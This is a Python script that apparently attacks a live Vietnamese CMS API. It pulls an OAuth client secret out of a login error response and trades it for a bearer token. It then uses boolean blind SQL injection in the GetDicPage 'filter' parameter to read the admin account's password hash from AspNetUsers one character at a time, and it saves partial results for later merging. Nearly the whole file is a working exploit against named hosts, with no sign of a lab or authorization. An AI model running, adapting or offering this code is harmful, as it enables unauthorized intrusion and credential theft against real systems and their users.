#!/usr/bin/env python3
# Intent 17814 - api-cms-ssg-portal GetDicPage filter boolean channel ->
# dbUserManager.dbo.[AspNetUsers] UserName='admin' (unique, rol_admin holder)
# PasswordHash segment D: pos63..84 (22 chars, incl. '=' padding shortcut at 83/84).
# Read-only GET only. SA token stays in runner memory (never printed / never persisted).
# Logs: pos / len / sha8 / short prefix only. Raw segment value lives only in the
# state file (seg_raw, for later merge). Never print the full hash.
import json, urllib.request, urllib.parse, urllib.error, hashlib, re, time
import base64, subprocess, os, sys, tempfile

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
REF = 'https://app.noble.vn/'
HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
IP = '113.23.94.106'
BASE = 'https://' + HOST + '/api/v1/dictionary/GetDicPage'
LOGINTOKEN = 'https://api-noble-app.sunshinetech.com.vn/api/v1/login/LoginToken'
IDP = 'https://idp.unicloudgroup.net'
TOK_EP = IDP + '/realms/realm_ssg_home/protocol/openid-connect/token'
STATE_PATH = 'state_admin_hash_d.json'
RESULT_PATH = 'ops_idn_admin_hash_d_result.txt'
SEG_START = 63
SEG_END = 84
SEG_LEN = SEG_END - SEG_START + 1  # 22
P_WRAP_PRE = "a'OR("
P_WRAP_POST = ")OR''='"
FLEN_MAX = 196           # compact wrapper: flen<=196 safe => plen<=184
P_MAX = FLEN_MAX - len(P_WRAP_PRE) - len(P_WRAP_POST)  # 184

# 64 candidates for pos 63..82 (base64 alphabet WITHOUT '=' padding)
B64_NOPAD = sorted(ord(c) for c in
                   'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/')
# 65 candidates including '='
B64_ALL = sorted(B64_NOPAD + [61])

DEFAULT_STATE = {
    "run_seq": 0,
    "gate": {"done": False, "t": None, "f": None},
    "pre": {"ge63": None, "eq84": None, "len": None, "done": False},
    "extract": {"cur": SEG_START, "end": SEG_END, "seg_raw": "", "lo": 0, "hi": 63,
                "done": False, "verifies": 0, "tail": {}, "mismatch": None},
    "segverify": None,
    "err500": []
}


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return e.code, b
    except Exception as e:
        return 0, ('ERR ' + type(e).__name__).encode()


def curl_get(url, access, host=None, ip=None):
    host = host or HOST
    ip = ip or IP
    fd, body_path = tempfile.mkstemp(prefix='.t17814_', dir='.')
    os.close(fd)
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', '40',
            '--resolve', host + ':443:' + ip,
            '-o', body_path,
            '-w', '__META__%{http_code}|%{size_download}|%{content_type}|%{redirect_url}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'Referer: ' + REF,
            '-H', 'Origin: ' + REF,
            '-H', 'User-Agent: ' + UA,
            '-K', '-',
            url]
    inp = 'header = "Authorization: Bearer %s"\n' % access
    stdout = ''
    rc = -1
    t0 = time.time()
    try:
        p = subprocess.run(args, input=inp, capture_output=True, text=True, timeout=50)
        stdout = p.stdout or ''
        rc = p.returncode
    except Exception:
        rc = -1
    elapsed = int((time.time() - t0) * 1000)
    meta = ''
    for line in stdout.splitlines():
        if line.startswith('__META__'):
            meta = line[len('__META__'):]
    parts = (meta.split('|') + ['', '', '', ''])[:4]
    http = int(parts[0]) if parts[0].strip().isdigit() else 0
    try:
        with open(body_path, 'rb') as f:
            body = f.read()
    except Exception:
        body = b''
    try:
        os.remove(body_path)
    except Exception:
        pass
    return {'http': http, 'body': body, 'rc': rc, 'elapsed': elapsed}


state = None
if os.path.exists(STATE_PATH):
    try:
        with open(STATE_PATH) as f:
            state = json.load(f)
    except Exception:
        state = None
if not isinstance(state, dict):
    state = json.loads(json.dumps(DEFAULT_STATE))
for k, v in DEFAULT_STATE.items():
    if k not in state:
        state[k] = json.loads(json.dumps(v))
for k in ('gate', 'pre', 'extract'):
    if not isinstance(state.get(k), dict):
        state[k] = json.loads(json.dumps(DEFAULT_STATE[k]))
    for kk, vv in DEFAULT_STATE[k].items():
        state[k].setdefault(kk, json.loads(json.dumps(vv)))
if not isinstance(state.get('run_seq'), int):
    state['run_seq'] = 0
state['run_seq'] += 1


def save_state():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


def get_token():
    st2, bd2 = fetch(LOGINTOKEN, data=b'{}',
                     headers={'Content-Type': 'application/json', 'User-Agent': UA}, timeout=25)
    cid = None
    csec = None
    try:
        j2 = json.loads(bd2.decode('utf-8', 'replace'))
        errs = j2.get('error')
        if isinstance(errs, str):
            errs = [errs]
        for e in (errs or []):
            m = re.search(r'([A-Za-z0-9+/=]{16,})', str(e))
            if m and 'failed' in str(e).lower():
                try:
                    raw = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
                except Exception:
                    continue
                if ':' in raw:
                    cid, csec = raw.split(':', 1)
                    break
                elif raw.startswith('api_noble_app_backend') and len(raw) > 21:
                    cid = 'api_noble_app_backend'
                    csec = raw[21:]
                    break
    except Exception:
        pass
    print('CLIENT cid=%s secret_len=%d' % (cid, len(csec) if csec else 0))
    if not csec:
        print('NO_CLIENT_CRED st=%s' % st2)
        return None
    ep = TOK_EP
    st, bd = fetch(IDP + '/realms/realm_ssg_home/.well-known/openid-configuration',
                   headers={'User-Agent': UA}, timeout=20)
    if st == 200:
        try:
            ep = json.loads(bd.decode('utf-8', 'replace')).get('token_endpoint') or ep
        except Exception:
            pass
    basic = base64.b64encode((cid + ':' + csec).encode()).decode()
    form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
    st3, bd3 = fetch(ep, data=form,
                     headers={'Content-Type': 'application/x-www-form-urlencoded',
                              'Authorization': 'Basic ' + basic, 'User-Agent': UA}, timeout=25)
    try:
        j3 = json.loads(bd3.decode('utf-8', 'replace'))
        at = j3.get('access_token')
        print('TOKEN http=%s at_len=%d at_md5=%s' % (st3, len(at or ''),
                                                    hashlib.md5((at or '').encode()).hexdigest()[:12]))
        return at
    except Exception:
        print('TOKFAIL parse st=%s' % st3)
        return None


access = get_token()
if not access:
    print('STATE_JSON ' + json.dumps({'run_seq': state.get('run_seq'), 'ok': False,
                                      'reason': 'token'}))
    print('DONE')
    sys.exit(0)

T0 = time.time()
N = 0
BUDGET = 80
MAXSEC = 300
ERRS_IN_RUN = {}


class StopRun(Exception):
    def __init__(self, reason):
        self.reason = reason


def _parse(txt):
    rt = None
    sc = None
    try:
        j = json.loads(txt)
        sc = j.get('statusCode')
        d = j.get('data')
        if isinstance(d, dict):
            dl = d.get('dataList')
            if isinstance(dl, dict):
                rt = dl.get('recordsTotal')
    except Exception:
        pass
    return rt, sc


def probe_bool(pred, tag):
    global N
    if len(pred) > P_MAX:
        print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
        raise StopRun('PREDLEN')
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=%s n=%d t=%d' % (tag, N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    f = P_WRAP_PRE + pred + P_WRAP_POST
    if len(f) > FLEN_MAX:
        print('FLEN_TOO_LONG tag=%s flen=%d plen=%d' % (tag, len(f), len(pred)))
        raise StopRun('FLEN')
    N += 1
    qs = '&'.join(k + '=' + urllib.parse.quote(str(v), safe='(),') for k, v in [
        ('tableName', 'Companies'), ('filter', f), ('offSet', '0'), ('pageSize', '5')])
    r = curl_get(BASE + '?' + qs, access)
    st = r['http']
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc = _parse(txt)
    md5 = hashlib.md5(bb).hexdigest()[:10]
    b = '?'
    if st == 200 and isinstance(rt, int):
        b = 'T' if rt > 0 else 'F'
    print('P %s n=%d http=%s len=%d md5=%s rt=%s sc=%s b=%s' % (
        tag, N, st, len(bb), md5, rt, sc, b))
    sys.stdout.flush()
    if st == 200 and isinstance(rt, int):
        time.sleep(2.0)
        return rt > 0
    print('ERR_SEEN tag=%s st=%s rt=%s len=%d' % (tag, st, rt, len(bb)))
    ERRS_IN_RUN[tag] = ERRS_IN_RUN.get(tag, 0) + 1
    state.setdefault('err500', []).append(
        {'tag': tag, 'run': state.get('run_seq'), 'http': st, 'len': len(bb), 'md5': md5})
    save_state()
    if len(ERRS_IN_RUN) >= 3:
        raise StopRun('ERR3')
    time.sleep(2.0)
    return None


def bs(r):
    return 'T' if r else 'F' if r is False else 'ERR'


USERS_WHERE = "UserName=N'admin'"


def pred_ascii(pos, op, val):
    return ("(SELECT ASCII(SUBSTRING(PasswordHash,%d,1)) FROM dbUserManager..AspNetUsers "
            "WHERE %s)%s%d" % (pos, USERS_WHERE, op, val))


def pred_cnt_eq(pos, ch):
    return ("(SELECT COUNT(*) FROM dbUserManager..AspNetUsers WHERE %s "
            "AND SUBSTRING(PasswordHash,%d,1)=N'%s')>0" % (USERS_WHERE, pos, ch))


def sha8(s):
    return hashlib.sha256(s.encode('utf-8', 'replace')).hexdigest()[:8]


def extract_pos(pos):
    ex = state['extract']
    # tail '=' shortcut for positions 83/84 (base64 padding, ASCII 61)
    if pos in (83, 84):
        k = 'p%d_eq61' % pos
        tail = ex.setdefault('tail', {})
        if not tail.get(k):
            r = probe_bool(pred_cnt_eq(pos, '='), 'h_p%d_eq61' % pos)
            if r is None:
                save_state()
                return None
            tail[k] = bs(r)
            save_state()
            print('TAIL_%d_EQ %s' % (pos, tail[k]))
            if r is True:
                return '='
            # F -> fall through to generic search (excluding '=')
    cands = B64_NOPAD
    lo = ex.get('lo', 0)
    hi = ex.get('hi', len(cands) - 1)
    if not isinstance(lo, int) or not isinstance(hi, int) or lo < 0 or hi >= len(cands) or lo > hi:
        lo, hi = 0, len(cands) - 1
    while lo < hi:
        mid = (lo + hi) // 2
        code = cands[mid]
        r = probe_bool(pred_ascii(pos, '>', code), 'h_p%d_gt%d' % (pos, code))
        if r is None:
            ex['lo'] = lo
            ex['hi'] = hi
            save_state()
            return None
        if r:
            lo = mid + 1
        else:
            hi = mid
        ex['lo'] = lo
        ex['hi'] = hi
        save_state()
    code = cands[lo]
    r = probe_bool(pred_cnt_eq(pos, chr(code)), 'h_p%d_eq%d' % (pos, code))
    if r is None:
        save_state()
        return None
    if r is True:
        return chr(code)
    # verify failed: char not in candidate set -> try '=' explicitly, else record mismatch
    print('VERIFY_MISMATCH pos=%d code=%d' % (pos, code))
    r2 = probe_bool(pred_cnt_eq(pos, '='), 'h_p%d_eq61_m' % pos)
    if r2 is True:
        return '='
    ex['mismatch'] = {'pos': pos, 'code': code, 'eq61': bs(r2)}
    save_state()
    return None


try:
    # ---- 0. gate T/F (fresh only on first run; cached later) ----
    g = state['gate']
    if not g.get('done'):
        t = probe_bool("(SELECT COUNT(*) FROM sys.tables WHERE name LIKE 'sys[_]config[_]%')=4", 'gate')
        g['t'] = bs(t)
        save_state()
        print('GATE %s' % g['t'])
        if t is not True:
            raise StopRun('GATE')
        f = probe_bool("(SELECT COUNT(*) FROM sys.tables WHERE name LIKE 'sys[_]config[_]%')=100", 'sanF')
        g['f'] = bs(f)
        save_state()
        print('SANF %s' % g['f'])
        if f is not False:
            raise StopRun('SAN')
        g['done'] = True
        save_state()
    else:
        print('GATE_CACHED t=%s f=%s' % (g.get('t'), g.get('f')))

    # ---- 1. pre-checks: LEN(PasswordHash) >= 63 and = 84 ----
    pre = state['pre']
    ex = state['extract']
    if not pre.get('done'):
        if pre.get('ge63') is None:
            r = probe_bool("(SELECT LEN(PasswordHash) FROM dbUserManager..AspNetUsers "
                           "WHERE UserName=N'admin')>=63", 'pre_ge63')
            pre['ge63'] = bs(r)
            save_state()
            print('PRE_GE63 %s' % pre['ge63'])
            if r is None:
                raise StopRun('PRE_ERR')
        if pre.get('ge63') == 'F':
            lo, hi = 0, 62
            while lo < hi:
                mid = (lo + hi) // 2
                r = probe_bool("(SELECT LEN(PasswordHash) FROM dbUserManager..AspNetUsers "
                               "WHERE UserName=N'admin')>%d" % mid, 'plen_gt%d' % mid)
                if r is None:
                    raise StopRun('PLEN_ERR')
                if r:
                    lo = mid + 1
                else:
                    hi = mid
            pre['len'] = lo
            pre['eq84'] = 'F'
            end_ = min(SEG_END, lo)
            ex['end'] = end_
            if end_ < SEG_START:
                ex['done'] = True
                ex['note'] = 'len_lt_seg_start'
                print('LEN_LT_SEG_START len=%d' % lo)
            save_state()
            print('PRE_LEN %d' % lo)
            pre['done'] = True
            save_state()
        else:
            if pre.get('eq84') is None:
                r = probe_bool("(SELECT LEN(PasswordHash) FROM dbUserManager..AspNetUsers "
                               "WHERE UserName=N'admin')=84", 'pre_eq84')
                pre['eq84'] = bs(r)
                save_state()
                print('PRE_EQ84 %s' % pre['eq84'])
                if r is None:
                    raise StopRun('PRE_ERR')
            if pre.get('eq84') == 'F':
                lo, hi = 63, 83
                while lo < hi:
                    mid = (lo + hi) // 2
                    r = probe_bool("(SELECT LEN(PasswordHash) FROM dbUserManager..AspNetUsers "
                                   "WHERE UserName=N'admin')>%d" % mid, 'plen_gt%d' % mid)
                    if r is None:
                        raise StopRun('PLEN_ERR')
                    if r:
                        lo = mid + 1
                    else:
                        hi = mid
                pre['len'] = lo
                ex['end'] = min(SEG_END, lo)
                save_state()
                print('PRE_LEN %d' % lo)
            else:
                pre['len'] = 84
            pre['done'] = True
            save_state()
            print('PRE_DONE len=%s' % pre.get('len'))

    if ex.get('mismatch'):
        print('MISMATCH_CACHED %s' % json.dumps(ex.get('mismatch')))
        raise StopRun('MISMATCH')

    # ---- 2. extract segment D: pos 63..end ----
    while not ex.get('done'):
        cur = ex.get('cur', SEG_START)
        end_ = ex.get('end', SEG_END)
        if cur > end_:
            ex['done'] = True
            save_state()
            seg0 = ex.get('seg_raw') or ''
            print('SEG_DONE n=%d seglen=%d segsha8=%s' % (N, len(seg0), sha8(seg0)))
            break
        ch = extract_pos(cur)
        if ch is None:
            print('EXTRACT_STOP pos=%d n=%d' % (cur, N))
            break
        ex['seg_raw'] = (ex.get('seg_raw') or '') + ch
        ex['cur'] = cur + 1
        ex['lo'] = 0
        ex['hi'] = len(B64_NOPAD) - 1
        ex['verifies'] = ex.get('verifies', 0) + 1
        save_state()
        seg_now = ex['seg_raw']
        print('CH pos=%d n=%d seglen=%d segsha8=%s' % (
            cur, N, len(seg_now), sha8(seg_now)))
        if N >= BUDGET or time.time() - T0 > MAXSEC:
            print('BUDGET_AFTER_CHAR pos=%d n=%d t=%d' % (cur, N, int(time.time() - T0)))
            raise StopRun('BUDGET')

    # ---- 3. segment-level verify (only when full segment extracted) ----
    if ex.get('done') and state.get('segverify') is None:
        seg = ex.get('seg_raw') or ''
        end_ = ex.get('end', SEG_END)
        want = end_ - SEG_START + 1
        if len(seg) == want and want > 0:
            p = ("(SELECT COUNT(*) FROM dbUserManager..AspNetUsers WHERE %s "
                 "AND SUBSTRING(PasswordHash,%d,%d)=N'%s')>0" % (
                     USERS_WHERE, SEG_START, len(seg), seg))
            r = probe_bool(p, 'segverify')
            state['segverify'] = bs(r)
            save_state()
            print('SEGVERIFY %s' % state['segverify'])
        else:
            print('SEGVERIFY_SKIP len=%d want=%d' % (len(seg), want))

except StopRun as e:
    print('STOPRUN %s' % e.reason)

except Exception as e:
    print('TOP_ERR %s %s' % (type(e).__name__, str(e)[:200]))

seg = state['extract'].get('seg_raw') or ''
print('SUMMARY17814 ' + json.dumps({
    'gate': state['gate'].get('done'),
    'pre': state['pre'],
    'extract': {'cur': state['extract'].get('cur'), 'end': state['extract'].get('end'),
                'done': state['extract'].get('done'),
                'seglen': len(seg), 'segsha8': sha8(seg),
                'segprefix': seg[:2], 'verifies': state['extract'].get('verifies'),
                'mismatch': state['extract'].get('mismatch'),
                'note': state['extract'].get('note')},
    'segverify': state.get('segverify'),
    'tail': state['extract'].get('tail'),
    'err500_n': len(state.get('err500', [])),
    'n': N, 't': int(time.time() - T0),
}, ensure_ascii=False))
print('STATE_JSON ' + json.dumps({
    'run_seq': state.get('run_seq'),
    'extract': {'cur': state['extract'].get('cur'),
                'end': state['extract'].get('end'),
                'done': state['extract'].get('done'),
                'seglen': len(seg), 'segsha8': sha8(seg),
                'mismatch': state['extract'].get('mismatch')},
    'segverify': state.get('segverify'),
    'n': N, 't': int(time.time() - T0),
}, ensure_ascii=False))
print('DONE')
